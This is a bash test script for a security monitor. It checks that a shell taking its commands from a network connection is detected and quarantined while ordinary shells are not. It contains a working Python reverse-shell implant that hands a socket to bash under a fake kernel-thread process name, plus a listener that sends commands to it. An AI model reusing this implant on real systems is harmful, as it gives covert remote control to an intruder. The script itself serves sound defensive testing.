#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0
# Phase 3W: a compiled program connects out and hands the connection to a
# shell. Nothing on any command line tells; what the shell reads from does.
source "$(dirname "$0")/lib.sh"
trap 'pkill -9 -u vtnet; vigil_uninstall >/dev/null 2>&1; userdel -rf vtnet 2>/dev/null; rm -rf /opt/vtnet; for p in "${BG_PIDS[@]}"; do pkill -9 -P "$p"; kill -9 "$p"; done 2>/dev/null' EXIT
useradd -m vtnet; mkdir -p /opt/vtnet
netns_client
cat >/opt/vtnet/listen.py <<'P'
import socket, sys, time
s = socket.create_server((sys.argv[1], 4444))
while True:
    c, _ = s.accept(); c.sendall(b"sleep 60; touch ~/ran\n"); time.sleep(0.01); globals().setdefault("k", []).append(c)
P
# As a program would: no word of it in an argument. argv[0] is a lie.
cat >/opt/vtnet/implant.py <<'P'
import os, socket, sys
s = socket.create_connection((sys.argv[1], 4444))
if sys.argv[2] == "script":
    os.dup2(s.fileno(), 0); os.execv("/bin/sh", ["sh", "/opt/vtnet/answer.sh"])
for f in (0, 1, 2): os.dup2(s.fileno(), f)
os.execv("/bin/bash", ["[kworker/u8:2]"])
P
echo 'sleep 4; echo answered >~/answered' >/opt/vtnet/answer.sh
ip netns exec vclient python3 /opt/vtnet/listen.py 0.0.0.0 & BG_PIDS+=($!)
start_bg local python3 /opt/vtnet/listen.py 127.0.0.1
vigil_install enforce desktop
OUT=10.99.0.2; ip -n vclient -4 -o addr show | grep -q "$OUT" || OUT=$(ip -n vclient -4 -o addr show scope global | awk '{sub("/.*","",$4); print $4; exit}')
frozen() { json_decisions | grep '"kind":"decision"' | grep -c '"network_shell"'; }
runuser -u vtnet -- python3 /opt/vtnet/implant.py "$OUT" script & a=$!
wait $a; [[ -e /home/vtnet/answered ]] || fail "a script that answers a connection was stopped"
(($(frozen) == 0)) || fail "a script that answers a connection was reported"
start_bg implant runuser -u vtnet -- python3 /opt/vtnet/implant.py "$OUT" shell
one() { (($(frozen) >= 1)); }; wait_until 15 one || fail "a shell on a connection to $OUT is not seen"
start_bg implant2 runuser -u vtnet -- python3 /opt/vtnet/implant.py 127.0.0.1 shell
two() { (($(frozen) >= 2)); }; wait_until 15 two || fail "a shell on a connection to this machine is not seen"
sleep 1; pgrep -u vtnet sleep >/dev/null && for p in $(pgrep -u vtnet sleep); do quarantined "$p" || fail "its command still runs ($p)"; done
# A terminal and a pipe are how people and tools use shells.
runuser -u vtnet -- python3 -c 'import pty; pty.spawn(["/bin/bash", "-c", "exit 0"])'
echo 'echo hi' | runuser -u vtnet -- /bin/bash >/dev/null
sleep 1; (($(frozen) == 2)) || fail "an ordinary shell was reported"
pass "a shell that takes its commands from the network is stopped"
